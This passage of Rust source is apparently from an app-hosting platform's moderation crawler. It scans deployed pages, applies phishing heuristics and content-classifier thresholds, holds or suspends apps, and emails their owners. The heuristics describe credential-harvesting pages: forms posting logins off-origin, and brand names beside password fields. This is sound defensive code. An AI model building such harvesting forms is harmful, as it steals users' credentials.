            if let Some(quote) = rest.chars().next().filter(|c| *c == '"' || *c == '\'') {
                let inner = &rest[quote.len_utf8()..];
                match inner.find(quote) {
                    Some(end) => (inner[..end].to_string(), &inner[end + quote.len_utf8()..]),
                    None => (inner.to_string(), ""),
                }
            } else {
                let end = rest
                    .find(|c: char| c.is_whitespace() || c == '>')
                    .unwrap_or(rest.len());
                (rest[..end].to_string(), &rest[end..])
            };
        attrs.insert(name, value);
        rest = tail;
    }
    attrs
}

fn decode_entities(s: &str) -> String {
    s.replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
        .replace("&nbsp;", " ")
}

/// One user-visible attribute value as its own text line: decoded,
/// collapsed and non-empty only. No copy-likeness filter: attributes join
/// the page's single text (no extra chunks), so even a lone short word
/// (`alt="fuck"`) reaches Jev, and stray tokens cost nothing.
fn push_attr_text(texts: &mut Vec<String>, value: Option<&String>) {
    let Some(value) = value else {
        return;
    };
    let collapsed = decode_entities(value)
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if !collapsed.is_empty() {
        texts.push(collapsed);
    }
}

/// Decide over the crawled pages. Pure: heuristic phishing signals first
/// (no Jev needed), then Jev thresholds, mirroring the gate's numbers.
pub fn decide(
    pages: &[PageReport],
    scores: Option<&[ChunkScores]>,
) -> (CrawlVerdict, Vec<CrawlFinding>) {
    for page in pages {
        if let Some(target) = &page.credential_posted_off_origin {
            return (
                CrawlVerdict::Suspend,
                vec![CrawlFinding {
                    page: page.path.clone(),
                    category: "phishing".to_string(),
                    signal: "heuristic".to_string(),
                    score: 1.0,
                    excerpt: format!("login or card form posts credentials to {target}"),
                }],
            );
        }
        if page.brand.is_some() && page.has_credential_field {
            return (
                CrawlVerdict::Suspend,
                vec![CrawlFinding {
                    page: page.path.clone(),
                    category: "phishing".to_string(),
                    signal: "heuristic".to_string(),
                    score: 1.0,
                    excerpt: format!(
                        "brand {:?} on a page asking for credentials",
                        page.brand.clone().unwrap_or_default()
                    ),
                }],
            );
        }
        if let Some(host) = &page.bad_host_hit {
            return (
                CrawlVerdict::Suspend,
                vec![CrawlFinding {
                    page: page.path.clone(),
                    category: "phishing".to_string(),
                    signal: "heuristic".to_string(),
                    score: 1.0,
                    excerpt: format!("link or form target on known-bad host {host}"),
                }],
            );
        }
    }
    let Some(scores) = scores else {
        return (CrawlVerdict::Error, Vec::new());
    };
    let mut findings = Vec::new();
    let mut hold = false;
    let mut queued = false;
    for (page, chunk) in pages.iter().zip(scores.iter()) {
        if chunk.minors > 0.5 || chunk.phishing > 0.9 || chunk.severity.round() == 3.0 {
            let category = if chunk.minors > 0.5 {
                "sexual_minors"
            } else if chunk.phishing > 0.9 {
                "phishing"
            } else {
                "severity"
            };
            return (
                CrawlVerdict::Suspend,
                vec![CrawlFinding {
                    page: page.path.clone(),
                    category: category.to_string(),
                    signal: "jev".to_string(),
                    score: (f64::from(chunk.phishing.max(chunk.minors).max(chunk.severity / 3.0))
                        * 100.0)
                        .round()
                        / 100.0,
                    excerpt: excerpt_of(page),
                }],
            );
        }
        if chunk.profanity >= 0.5 {
            hold = true;
            push_jev_finding(&mut findings, page, "profanity", f64::from(chunk.profanity));
        } else if chunk.severity.round() == 2.0 {
            queued = true;
            push_jev_finding(&mut findings, page, "severity", f64::from(chunk.severity));
        } else if chunk.hate >= 0.5 {
            queued = true;
            push_jev_finding(&mut findings, page, "hate", f64::from(chunk.hate));
        }
    }
    if hold {
        (CrawlVerdict::Hold, findings)
    } else if queued {
        (CrawlVerdict::Queue, findings)
    } else {
        (CrawlVerdict::Pass, Vec::new())
    }
}

fn push_jev_finding(out: &mut Vec<CrawlFinding>, page: &PageReport, category: &str, score: f64) {
    if out.len() >= 25 {
        return;
    }
    out.push(CrawlFinding {
        page: page.path.clone(),
        category: category.to_string(),
        signal: "jev".to_string(),
        score: (score * 100.0).round() / 100.0,
        excerpt: excerpt_of(page),
    });
}

fn excerpt_of(page: &PageReport) -> String {
    let joined = page.texts.join(" ");
    joined.chars().take(100).collect()
}

/// Crawl one app: fetch `/` plus same-origin links, extract, classify, record
/// and apply. `now` is injected (tests run it on a fake clock); the M2
/// "≤ 60 s" bound is met because the deploy hook spawns this immediately and
/// the whole crawl is bounded by `(1 + max_pages) × timeout` plus one Jev
/// call, well under a minute at the default 5 s timeout with buffered
/// follow-ups.
pub async fn crawl_app<F: PageFetch>(
    pool: &SqlitePool,
    app: &App,
    fetch: &F,
    jev: Option<&JevClient>,
    cfg: &CrawlConfig,
    now: i64,
) -> anyhow::Result<(CrawlResult, CrawlEffects)> {
    crawl_app_at(
        pool,
        app,
        fetch,
        jev,
        cfg,
        now,
        &format!("https://{}.outer.now/", app.slug),
    )
    .await
}

/// [`crawl_app`] with an explicit page root: the native fleet serves
/// `<slug>.outer.now`, while a hosted app serves under the configured
/// domain through Noite's edge. The root is operator config, never a URL a
/// crawled page chose.
pub async fn crawl_app_at<F: PageFetch>(
    pool: &SqlitePool,
    app: &App,
    fetch: &F,
    jev: Option<&JevClient>,
    cfg: &CrawlConfig,
    now: i64,
    page_root: &str,
) -> anyhow::Result<(CrawlResult, CrawlEffects)> {
    let page_url = url::Url::parse(page_root)?;
    // Bind the crawl to the hosted release serving before the first page
    // is read. A verdict is applied only if that same release is still
    // serving after classification; otherwise it is discarded and the next
    // sweep retries (an abuse report stays queued because the watermark is
    // untouched).
    let release = match fetch.release_binding().await {
        Ok(release) => release,
        Err(reason) => {
            tracing::warn!(
                slug = %app.slug,
                error = %reason,
                "after-live crawl: hosted release unavailable, discarding"
            );
            return Ok(discarded_crawl(0));
        }
    };
    let root = match fetch.fetch("/").await {
        Ok(page) => page,
        Err(err) => {
            tracing::warn!(slug = %app.slug, error = %err, "after-live crawl: / unreachable, failing open");
            write_check(pool, &app.id, CrawlVerdict::Error, &[], None, now).await?;
            return Ok((
                CrawlResult {
                    verdict: CrawlVerdict::Error,
                    findings: Vec::new(),
                    pages_crawled: 0,
                    skipped_unchanged: false,
                },
                CrawlEffects::default(),
            ));
        }
    };
    // A hosted root answered by a Noite state page or the edge's own refusal
    // is not the app: recording a pass from it would falsely lift a hold and
    // mail "came back clean". Treat it as no evidence: no check row, no
    // watermark, no effects.
    if app.platform == crate::platform::PlatformKind::Noite && !hosted_page_is_evidence(&root) {
        tracing::info!(
            slug = %app.slug,
            status = root.status,
            "after-live crawl: hosted gate/state/non-app response is not evidence"
        );
        return Ok((
            CrawlResult {
                verdict: CrawlVerdict::Error,
                findings: Vec::new(),
                pages_crawled: 0,
                skipped_unchanged: false,
            },
            CrawlEffects::default(),
        ));
    }
    let mut pages = vec![root];
    let first = extract_page(
        std::str::from_utf8(&pages[0].body).unwrap_or(""),
        &page_url,
        &cfg.bad_hosts,
    );
    let mut first = first;
    first.path = "/".to_string();
    let mut links: Vec<String> = first.links.clone();
    links.truncate(cfg.max_pages);
    let mut reports = vec![first];
    if !links.is_empty() {
        use futures::stream::{self, StreamExt};
        let fetched: Vec<(String, Result<FetchedPage, String>)> = stream::iter(links)
            .map(|path| async move {
                let got = fetch.fetch(&path).await;
                (path, got)
            })
            .buffered(4)
            .collect()
            .await;
        for (path, got) in fetched {
            let Ok(page) = got else { continue };
            if app.platform == crate::platform::PlatformKind::Noite
                && !hosted_page_is_evidence(&page)
            {
                continue;
            }
            if !page.content_type.is_empty()
                && !page.content_type.contains("text/html")
                && !page.content_type.contains("text/plain")
            {
                continue;
            }
            let Ok(joined) = page_url.join(&path) else {
                continue;
            };
            let mut report = extract_page(
                std::str::from_utf8(&page.body).unwrap_or(""),
                &joined,
                &cfg.bad_hosts,
            );
            report.path = path;
            pages.push(page);
            reports.push(report);
        }
    }
    let pages_crawled = reports.len();

    // Skip unchanged pages: when the body hashes match the previous crawl,
    // only the watermark advances — no Jev call, no new check row.
    let pages_hash = hash_pages(&pages);
    if let Some((last_hash, last_verdict)) = last_crawl_hash(pool, &app.id).await? {
        if last_hash == pages_hash && matches!(last_verdict.as_str(), "pass" | "queue") {
            let verdict = if last_verdict == "queue" {
                CrawlVerdict::Queue
            } else {
                CrawlVerdict::Pass
            };
            if let Some(stale) =
                discard_if_release_moved(fetch, app, release.as_deref(), pages_crawled).await
            {
                return Ok(stale);
            }
            // A held app re-crawled with the pages that passed before is
            // clean: the lift edge runs here too, never only on a fetch.
            let effects = apply_verdict(pool, app, verdict, &[], now).await?;
            return Ok((
                CrawlResult {
                    verdict,
                    findings: Vec::new(),
                    pages_crawled,
                    skipped_unchanged: true,
                },
                effects,
            ));
        }
    }

    let with_text: Vec<usize> = reports
        .iter()
        .enumerate()
        .filter(|(_, r)| !r.texts.join(" ").trim().is_empty())
        .map(|(i, _)| i)
        .collect();
    let scores: Option<Vec<ChunkScores>> = match (&jev, with_text.is_empty()) {
        (_, true) => Some(vec![ChunkScores::default(); reports.len()]),
        (Some(client), false) => {
            // Texts and their report indices, in order, so the scores map
            // back onto the right pages below.
            let mut indexed: Vec<(usize, String)> = Vec::new();
            let mut total = 0;
            for i in with_text {
                let joined = reports[i].texts.join("\n");
                if total >= MAX_CRAWL_TEXT_BYTES {
                    break;
                }
                let mut text = joined;
                text.truncate(MAX_CRAWL_TEXT_BYTES - total);
                total += text.len();
                indexed.push((i, text));
            }
            let texts: Vec<String> = indexed.iter().map(|(_, t)| t.clone()).collect();
            match client.classify_crawl(&texts).await {
                CrawlClassify::Done(Ok(chunk_scores)) => {
                    crate::ops_alerts::record_heartbeat_ok(pool, crate::ops_alerts::KIND_JEV, now)
                        .await;
                    let mut full = vec![ChunkScores::default(); reports.len()];
                    for ((i, _), score) in indexed.iter().zip(chunk_scores.iter()) {
                        full[*i] = *score;
                    }
                    Some(full)
                }
                CrawlClassify::Done(Err(err)) => {
                    crate::ops_alerts::record_heartbeat_err(
                        pool,
                        crate::ops_alerts::KIND_JEV,
                        now,
                        &err.to_string(),
                    )
                    .await;
                    tracing::warn!(slug = %app.slug, error = %err, "after-live crawl: Jev unavailable, failing open");
                    None
                }
                CrawlClassify::Deferred => {
                    // Gate-first: a pre-live gate holds every classifier slot.
                    // Defer, don't degrade: no verdict, no check row and no
                    // watermark touch, so the app stays due and the next sweep
                    // retries with Jev. A minute-scale delay: the sweep runs
                    // every five minutes and the post-deploy hook's app is due
                    // until its first crawl lands.
                    tracing::info!(slug = %app.slug, "after-live crawl: gate holds the classifier, deferring to the next sweep");
                    return Ok((
                        CrawlResult {
                            verdict: CrawlVerdict::Error,
                            findings: Vec::new(),
                            pages_crawled,
                            skipped_unchanged: false,
                        },
                        CrawlEffects::default(),
                    ));
                }
            }
        }
        (None, false) => None,
    };
    // No Jev client at all (localhost dev without the Cloudflare pair): the
    // heuristic signals above still apply; otherwise fail open like an
    // outage.
    let (verdict, findings) = decide(&reports, scores.as_deref());
    if let Some(stale) =
        discard_if_release_moved(fetch, app, release.as_deref(), pages_crawled).await
    {
        return Ok(stale);
    }
    let mut scores = serde_json::json!({
        "pages_hash": pages_hash,
        "pages": reports.iter().map(|r| r.path.clone()).collect::<Vec<_>>(),
    });
    if let Some(release) = &release {
        scores["release"] = serde_json::json!(release);
    }
    let scores_json = scores.to_string();
    write_check(pool, &app.id, verdict, &findings, Some(&scores_json), now).await?;
    let effects = apply_verdict(pool, app, verdict, &findings, now).await?;
    Ok((
        CrawlResult {
            verdict,
            findings,
            pages_crawled,
            skipped_unchanged: false,
        },
        effects,
    ))
}

/// A crawl whose verdict was discarded before any state or watermark
/// change: no check row, no applied verdict, and the next sweep retries.
fn discarded_crawl(pages_crawled: usize) -> (CrawlResult, CrawlEffects) {
    (
        CrawlResult {
            verdict: CrawlVerdict::Error,
            findings: Vec::new(),
            pages_crawled,
            skipped_unchanged: false,
        },
        CrawlEffects::default(),
    )
}

/// Discard the crawl when the hosted release bound before fetching is no
/// longer the one serving. Native crawls (no binding) never reach here.
async fn discard_if_release_moved<F: PageFetch>(
    fetch: &F,
    app: &App,
    release: Option<&str>,
    pages_crawled: usize,
) -> Option<(CrawlResult, CrawlEffects)> {
    let release = release?;
    match fetch.release_current(release).await {
        Ok(true) => None,
        Ok(false) => {
            tracing::info!(
                slug = %app.slug,
                release,
                "after-live crawl: hosted release moved, discarding verdict"
            );
            Some(discarded_crawl(pages_crawled))
        }
        Err(reason) => {
            tracing::warn!(
                slug = %app.slug,
                release,
                error = %reason,
                "after-live crawl: hosted release check failed, discarding verdict"
            );
            Some(discarded_crawl(pages_crawled))
        }
    }
}

fn hash_pages(pages: &[FetchedPage]) -> String {
    let mut hasher = Sha256::new();
    // The classifier version prefixes the hash, so a model bump re-crawls
    // every app once instead of trusting the previous model's pass: a
    // stored hash from an older version simply never matches. No migration:
    // the first post-bump sweep re-classifies unchanged pages, then the
    // new rows carry the new hash again.
    hasher.update(super::gate::gate_version().as_bytes());
    hasher.update([0]);
    for page in pages {
        hasher.update(page.path.as_bytes());
        hasher.update([0]);
        let mut body = Sha256::new();
        body.update(&page.body);
        hasher.update(body.finalize());
        hasher.update([0]);
    }
    hex::encode(hasher.finalize())
}

async fn last_crawl_hash(
    pool: &SqlitePool,
    app_id: &str,
) -> anyhow::Result<Option<(String, String)>> {
    let row: Option<(Option<String>, String)> = sqlx::query_as(
        "SELECT scores, verdict FROM moderation_check \
         WHERE app_id = ?1 AND stage = 'crawl' ORDER BY created_at DESC LIMIT 1",
    )
    .bind(app_id)
    .fetch_optional(pool)
    .await?;
    let Some((scores, verdict)) = row else {
        return Ok(None);
    };
    let hash: Option<String> = scores
        .and_then(|s| serde_json::from_str::<serde_json::Value>(&s).ok())
        .and_then(|v| v.get("pages_hash")?.as_str().map(str::to_string));
    Ok(hash.map(|h| (h, verdict)))
}

async fn touch_crawl(pool: &SqlitePool, app_id: &str, now: i64) -> anyhow::Result<()> {
    sqlx::query("UPDATE app SET last_crawl_at = ?1 WHERE id = ?2")
        .bind(now)
        .bind(app_id)
        .execute(pool)
        .await?;
    Ok(())
}

/// Write the crawl's `moderation_check` row (stage `crawl`). Deploy and sha
/// stay NULL: the after-live stages have no deploy row of their own, and the
/// queue reads these rows on their own id.
async fn write_check(
    pool: &SqlitePool,
    app_id: &str,
    verdict: CrawlVerdict,
    findings: &[CrawlFinding],
    scores_json: Option<&str>,
    now: i64,
) -> anyhow::Result<()> {
    let id = uuid::Uuid::new_v4().to_string();
    let findings_json = serde_json::to_string(findings).unwrap_or_else(|_| "[]".to_string());
    sqlx::query(
        "INSERT INTO moderation_check (id, app_id, deploy_id, sha, stage, findings, scores, verdict, created_at)
         VALUES (?1, ?2, NULL, NULL, 'crawl', ?3, ?4, ?5, ?6)",
    )
    .bind(id)
    .bind(app_id)
    .bind(findings_json)
    .bind(scores_json)
    .bind(verdict.as_str())
    .bind(now)
    .execute(pool)
    .await?;
    Ok(())
}

/// Record the verdict's database effects and build the caller's side effects.
/// Every edge is one named transition, each CASed on its from-state, so this
/// is the only place a crawl writes `moderation_state`:
///
/// | from → to | verdict | effects |
/// | --- | --- | --- |
/// | `ok` → `held` | Hold | owner email |
/// | `ok` → `suspended` | Suspend | stop, owner email |
/// | `held` → `ok` | Pass, native only | owner email |
///
/// Anything else is a no-op: a suspended app never lifts by crawl (admin
/// only), a held app stays held on Queue/Hold/Suspend/Error, and emails fire
/// only on a transition (repeated crawls while held stay silent). A hosted
/// hold never lifts by crawl either: until a Noite look-token/internal
/// content read exists, a hosted crawl cannot prove what the app renders
/// behind the edge, so only an explicit admin action lifts it.
async fn apply_verdict(
    pool: &SqlitePool,
    app: &App,
    verdict: CrawlVerdict,
    findings: &[CrawlFinding],
    now: i64,
) -> anyhow::Result<CrawlEffects> {
    touch_crawl_unless_error(pool, &app.id, verdict, now).await?;
    let current = current_state(pool, &app.id).await?;
    match (current, verdict) {
        (Some(ModerationState::Held), CrawlVerdict::Pass)
            if app.platform == crate::platform::PlatformKind::Native =>
        {
            hold_lift(pool, app).await
        }
        (Some(ModerationState::Ok), CrawlVerdict::Hold)
        | (Some(ModerationState::Ok), CrawlVerdict::Suspend) => {
            escalate(pool, app, verdict, findings).await
        }
        _ => Ok(CrawlEffects::default()),
    }
}

/// The `moderation_state` column as it stands now. The `App` a caller holds
/// can predate a transition (the post-deploy hook loads it before the
/// deploy), so every edge reads the row itself.
async fn current_state(pool: &SqlitePool, app_id: &str) -> anyhow::Result<Option<ModerationState>> {
    let raw: Option<String> = sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = ?1")
        .bind(app_id)
        .fetch_optional(pool)
        .await?;
    match raw {
        Some(raw) => Ok(Some(ModerationState::parse(&raw)?)),
        None => Ok(None),
    }
}

/// The native lift edge (`held → ok`): a crawl of the held app's own fleet
/// came back clean. The CAS keeps a concurrent admin action authoritative;
/// and the owner gets one short mail. Suspended apps never take this edge
/// (spec §15.2: an admin restores them), and a hosted app never takes it
/// either: the caller only reaches here for a native row, because a hosted
/// crawl cannot see behind the edge.
async fn hold_lift(pool: &SqlitePool, app: &App) -> anyhow::Result<CrawlEffects> {
    let done = sqlx::query(
        "UPDATE app SET moderation_state = 'ok' WHERE id = ?1 AND moderation_state = 'held'",
    )
    .bind(&app.id)
    .execute(pool)
    .await?;
    if done.rows_affected() == 0 {
        return Ok(CrawlEffects::default());
    }
    crate::platform::policy::mark_pool_best_effort(pool, &app.id, false, crate::apps::now_ms())
        .await;
    let mut effects = CrawlEffects {
        purge_host: true,
        ..CrawlEffects::default()
    };
    let owner_email: Option<String> = sqlx::query_scalar("SELECT email FROM user WHERE id = ?1")
        .bind(&app.owner_id)
        .fetch_optional(pool)
        .await?;
    if let Some(email_to) = owner_email {
        effects.email_to = Some(email_to);
        effects.email_kind = Some(CrawlMailKind::Lift);
        effects.email_subject = Some(format!("Outer lifted the hold on {}", app.slug));
        effects.email_body = Some(format!(
            "Outer lifted the hold on https://{slug}.outer.now: a crawl of its rendered pages came back clean, so visitors see the app again.\n\
             \n\
             Keep the page that was flagged clean and the app stays up.\n",
            slug = app.slug,
        ));
    }
    Ok(effects)
}

/// The escalation edges out of `ok`: `ok → held` (Hold) and `ok →
/// suspended` (Suspend). Both hold the CAS on `ok`, so a suspended app is
/// never downgraded to held and a held app never turns suspended.
async fn escalate(
    pool: &SqlitePool,
    app: &App,
    verdict: CrawlVerdict,
    findings: &[CrawlFinding],
) -> anyhow::Result<CrawlEffects> {
    let (state, stop) = match verdict {
        CrawlVerdict::Suspend => (ModerationState::Suspended, true),
        _ => (ModerationState::Held, false),
    };
    let done = sqlx::query(
        "UPDATE app SET moderation_state = ?1 WHERE id = ?2 AND moderation_state = 'ok'",
    )
    .bind(state.as_str())
    .bind(&app.id)
    .execute(pool)
    .await?;
    if done.rows_affected() == 0 {
        return Ok(CrawlEffects::default());
    }
    crate::platform::policy::mark_pool_best_effort(pool, &app.id, false, crate::apps::now_ms())
        .await;
    let owner_email: Option<String> = sqlx::query_scalar("SELECT email FROM user WHERE id = ?1")
        .bind(&app.owner_id)
        .fetch_optional(pool)
        .await?;
    let Some(email_to) = owner_email else {
        return Ok(CrawlEffects {
            stop_fleet: stop,
            purge_host: true,
            ..CrawlEffects::default()
        });
    };
    let first = findings.first();
    let email_kind = match verdict {
        CrawlVerdict::Suspend => CrawlMailKind::Suspend,
        _ => CrawlMailKind::Hold,
    };
    let (email_subject, email_body) = match verdict {
        CrawlVerdict::Suspend => (
            format!("Outer suspended {} for review", app.slug),
            format!(
                "Outer suspended https://{slug}.outer.now because a crawl of its rendered pages flagged {what}.\n\
                 \n\
                 The app is stopped and visitors see a suspended page. Fix the cause (often a login or payment form \
                 posting somewhere unexpected, or page text the content check flags). An admin reviews suspended \
                 apps; call `request_review` to put it in the review queue, or reply to this email.\n\
                 \n\
                 If you believe this is a mistake, reply to this email with why.\n",
                slug = app.slug,
                what = first.map(|f| format!("{} ({})", f.page, f.excerpt)).unwrap_or_else(|| "harmful content".to_string()),
            ),
        ),
        _ => (
            format!("Outer held {} for review", app.slug),
            if app.platform == crate::platform::PlatformKind::Noite {
                format!(
                    "Outer held https://{slug}.outer.now because a crawl of its rendered pages flagged {what}.\n\
                     \n\
                     Visitors see a \"being reviewed\" page until an admin lifts the hold. Hosted apps cannot \
                     be re-crawled behind the edge without a look token yet, so a clean crawl or \
                     `request_review` will not lift this hold. Fix the flagged text, then call \
                     `request_review` or reply to this email to reach the admin queue.\n\
                     \n\
                     If you believe this is a mistake, reply to this email.\n",
                    slug = app.slug,
                    what = first.map(|f| format!("{} ({})", f.page, f.excerpt)).unwrap_or_else(|| "flagged content".to_string()),
                )
            } else {
                format!(
                    "Outer held https://{slug}.outer.now because a crawl of its rendered pages flagged {what}.\n\
                     \n\
                     Visitors see a \"being reviewed\" page until the hold lifts. Fix the flagged text (often \
                     visitor-written content stored in the app's database): a clean crawl after your next \
                     successful deploy lifts this automatically, or call `request_review` after fixing the data.\n\
                     \n\
                     If you believe this is a mistake, reply to this email.\n",
                    slug = app.slug,
                    what = first.map(|f| format!("{} ({})", f.page, f.excerpt)).unwrap_or_else(|| "flagged content".to_string()),
                )
            },
        ),
    };
    Ok(CrawlEffects {
        email_to: Some(email_to),
        email_subject: Some(email_subject),
        email_body: Some(email_body),
        email_kind: Some(email_kind),
        stop_fleet: stop,
        purge_host: true,
    })
}

async fn touch_crawl_unless_error(
    pool: &SqlitePool,
    app_id: &str,
    verdict: CrawlVerdict,
    now: i64,
) -> anyhow::Result<()> {
    // An error leaves the watermark alone so the next sweep retries soon.
    if verdict == CrawlVerdict::Error {
        return Ok(());
    }
    touch_crawl(pool, app_id, now).await
}

/// Apps due for a crawl at `now`: never crawled since the last deploy
/// (`last_crawl_at IS NULL`), past their visibility's re-crawl cadence while
/// awake, or carrying an unreviewed abuse report newer than the last crawl.
/// Only serving, awake, live, deployed apps — never a stopped, held or
/// suspended app, and never anything asleep (the crawl must not wake).
pub async fn due_apps(pool: &SqlitePool, cfg: &CrawlConfig, now: i64) -> anyhow::Result<Vec<App>> {
    let public_due = now.saturating_sub(cfg.public_interval.as_millis() as i64);
    let unlisted_due = now.saturating_sub(cfg.unlisted_interval.as_millis() as i64);
    // Hosted apps are opt-in (`OUTER_CRAWL_HOSTED`): their pages are fetched
    // through Noite's edge, which can wake a sleeping project, so the sweep
    // never includes them by default. A hosted app has no local
    // `last_deploy_sha` (Noite owns the deploy); whether its edge may answer
    // is decided by the shared ingress proof at fetch time, never here, so
    // this query holds no second freshness policy.
    let platform = if cfg.hosted {
        "(a.platform = 'native' OR a.platform = 'noite') AND \
         (a.platform = 'noite' OR a.last_deploy_sha IS NOT NULL)"
    } else {
        "a.platform = 'native' AND a.last_deploy_sha IS NOT NULL"
    };
    let sql = format!(
        "SELECT a.id FROM app AS a WHERE {platform} AND {} \
         AND a.asleep_since IS NULL \
         AND (a.last_crawl_at IS NULL \
              OR (a.visibility = 'public' AND a.last_crawl_at <= ?1) \
              OR (a.visibility = 'unlisted' AND a.last_crawl_at <= ?2) \
              OR EXISTS (SELECT 1 FROM moderation_check c WHERE c.app_id = a.id \
                         AND c.stage = 'report' AND c.reviewed_by IS NULL \
                         AND c.created_at > COALESCE(a.last_crawl_at, 0))) \
         ORDER BY a.last_crawl_at ASC LIMIT ?3",
        crate::apps::serving::serving_sql!(),
    );
    let ids: Vec<(String,)> = sqlx::query_as(sqlx::AssertSqlSafe(sql))
        .bind(public_due)
        .bind(unlisted_due)
        .bind(SWEEP_BATCH)
        .fetch_all(pool)
        .await?;
    let mut apps = Vec::with_capacity(ids.len());
    for (id,) in ids {
        if let Some(app) = crate::apps::get_by_id(pool, &id).await? {
            apps.push(app);
        }
    }
    Ok(apps)
}

/// One sweep tick: crawl every due app, apply each verdict's effects
/// (owner email; state travels through the hosted policy reconcile).
pub async fn sweep_once(deps: &SweepDeps) -> anyhow::Result<Vec<(String, CrawlVerdict)>> {
    let now = crate::apps::now_ms();
    let mut done = Vec::new();
    for app in due_apps(&deps.pool, &deps.cfg, now).await? {
        // The sweep never wakes: skip anything that fell asleep since the
        // selection read.
        if app.asleep_since.is_some() {
            continue;
        }
        let Some((fetch, page_root)) = fetch_for(&app, deps.hosted.as_ref(), deps.cfg.page_timeout)
        else {
            tracing::warn!(slug = %app.slug, "crawl sweep: no fetcher for this app");
            continue;
        };
        match crawl_app_at(
            &deps.pool,
            &app,
            &fetch,
            deps.jev.as_ref(),
            &deps.cfg,
            now,
            &page_root,
        )
        .await
        {
            Ok((result, effects)) => {
                apply_effects(&deps.effects, &app, &effects).await;
                done.push((app.slug.clone(), result.verdict));
            }
            Err(err) => {
                tracing::warn!(slug = %app.slug, error = %format!("{err:#}"), "crawl sweep failed");
            }
        }
    }
    Ok(done)
}

pub async fn apply_effects(deps: &EffectDeps, app: &App, effects: &CrawlEffects) {
    // A hosted app has no native fleet and no native edge cache. Its
    // effective state travels through the hosted policy reconcile; reaching
    // Cloudflare or a local fleet here would be a side effect on the wrong
    // platform.
    let (Some(to), Some(subject), Some(body), Some(kind)) = (
        &effects.email_to,
        &effects.email_subject,
        &effects.email_body,
        &effects.email_kind,
    ) else {
        return;
    };
    // Safety notices carry no narrower scope: the footer and one-click link
    // stop all mail, and the why-line says so plainly.
    let ctx = crate::alerts::Ctx {
        pool: &deps.pool,
        sender: &deps.sender,
        issuer: &deps.issuer,
        key: &deps.key,
    };
    match crate::alerts::send_managed(
        &ctx,
        crate::alerts::ManagedMail {
            to,
            user_id: Some(&app.owner_id),
            scope: crate::alerts::SCOPE_ALL,
            subject: subject.clone(),
            body: body.clone(),
            why: "You get this because Outer's review flagged your app; this link stops all Outer mail, including safety notices.",
            manage: None,
            debounce: Some((
                app.id.clone(),
                kind.ledger_kind(),
                24 * 3_600_000,
            )),
            now: crate::apps::now_ms(),
        },
    )
    .await
    {
        crate::alerts::SendOutcome::Sent | crate::alerts::SendOutcome::Suppressed => {}
        crate::alerts::SendOutcome::Failed => {
            tracing::warn!(slug = %app.slug, "crawl email failed");
        }
    }
}

/// The post-deploy hook's precondition (spec §15.2): a held app never wakes
/// for visitors, so its fleet may be asleep when the crawl runs and the
/// loopback fetch would fail open. Wake it first, then re-read the row so the
/// crawl sees the current state (the caller's `App` predates the deploy).
/// `ok` apps keep today's behavior; suspended apps are not woken (a crawl
/// never lifts a suspension).
pub async fn prepare_deploy_crawl(pool: &SqlitePool, app: &App) -> App {
    // Hosted apps have no local fleet to wake: the crawl fetches through
    // the hosted edge, so this only re-reads the row (the caller's `App`
    // predates the deploy) so the crawl sees the current state. A reload
    // failure keeps the caller's row.
    match crate::apps::get_by_id(pool, &app.id).await {
        Ok(Some(current)) => current,
        Ok(None) => app.clone(),
        Err(err) => {
            tracing::warn!(slug = %app.slug, error = %format!("{err:#}"), "post-deploy crawl: app reload failed");
            app.clone()
        }
    }
}

/// What performing a crawl's side effects needs: the pool, mailbox, issuer
/// and unsubscribe key behind the safety-notice mail, plus the apps
/// domain. Shared by the sweep and the proxy's report path.
#[derive(Clone)]
pub struct EffectDeps {
    pub pool: sqlx::SqlitePool,
    pub sender: crate::auth::EmailSender,
    pub issuer: String,
    pub key: Vec<u8>,
    pub apps_domain: String,
}

/// Everything one sweep tick needs: explicit dependencies, no globals.
#[derive(Clone)]
pub struct SweepDeps {
    pub pool: SqlitePool,
    pub cfg: CrawlConfig,
    pub jev: Option<JevClient>,
    pub effects: EffectDeps,
    /// Hosted crawl path (`OUTER_CRAWL_HOSTED` + a configured Noite edge).
    /// `None` leaves hosted apps out of the sweep.
    pub hosted: Option<HostedCrawl>,
}

/// The periodic re-crawl loop (spec §15.2: public apps daily while awake).
/// A missed tick only delays a crawl; the next tick catches up.
pub fn spawn_sweep(deps: SweepDeps) -> tokio::task::JoinHandle<()> {
    tokio::spawn(async move {
        let mut timer = tokio::time::interval(SWEEP_INTERVAL);
        timer.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);
        loop {
            timer.tick().await;
            if let Err(err) = sweep_once(&deps).await {
                tracing::warn!(error = %format!("{err:#}"), "crawl sweep tick failed");
            }
        }
    })
}

/// Validate and normalize an abuse report from `/.outer/report`. Pure, so
/// the proxy and tests share the rules: a fixed reason set, bounded text.
pub fn normalize_report(reason: &str, details: &str) -> Result<(String, String), &'static str> {
    let reason = reason.trim().to_ascii_lowercase();
    if !matches!(
        reason.as_str(),
        "phishing" | "profanity" | "spam" | "abuse" | "other"
    ) {
        return Err("choose a reason: phishing, profanity, spam, abuse or other");
    }
    let details = details.trim().replace('\r', "");
    if details.is_empty() {
        return Err("describe what you saw");
    }
    if details.chars().count() > 4000 {
        return Err("keep the description under 4000 characters");
    }
    Ok((reason, details))
}

/// Record an abuse report as a `moderation_check` row with stage `report`
/// (verdict `flag`): it surfaces in the admin queue immediately, and the
/// next crawl sweep picks the app up for a re-crawl. Returns the check id.
pub async fn record_report(
    pool: &SqlitePool,
    app_id: &str,
    sha: Option<&str>,
    reason: &str,
    details: &str,
    now: i64,
) -> anyhow::Result<String> {
    let mut conn = pool.acquire().await?;
    record_report_in(&mut conn, app_id, sha, reason, details, now).await
}

/// Insert one report queue row on the caller's connection/transaction, so
/// the report handler can commit it atomically with its quota claim.
pub(crate) async fn record_report_in(
    conn: &mut SqliteConnection,
    app_id: &str,
    sha: Option<&str>,
    reason: &str,
    details: &str,
    now: i64,
) -> anyhow::Result<String> {
    let id = uuid::Uuid::new_v4().to_string();
    let findings = serde_json::json!([{ "reason": reason, "details": details }]).to_string();
    sqlx::query(
        "INSERT INTO moderation_check (id, app_id, deploy_id, sha, stage, findings, scores, verdict, created_at)
         VALUES (?1, ?2, NULL, ?3, 'report', ?4, NULL, 'flag', ?5)",
    )
    .bind(&id)
    .bind(app_id)
    .bind(sha)
    .bind(findings)
    .bind(now)
    .execute(&mut *conn)
    .await?;
    Ok(id)
}

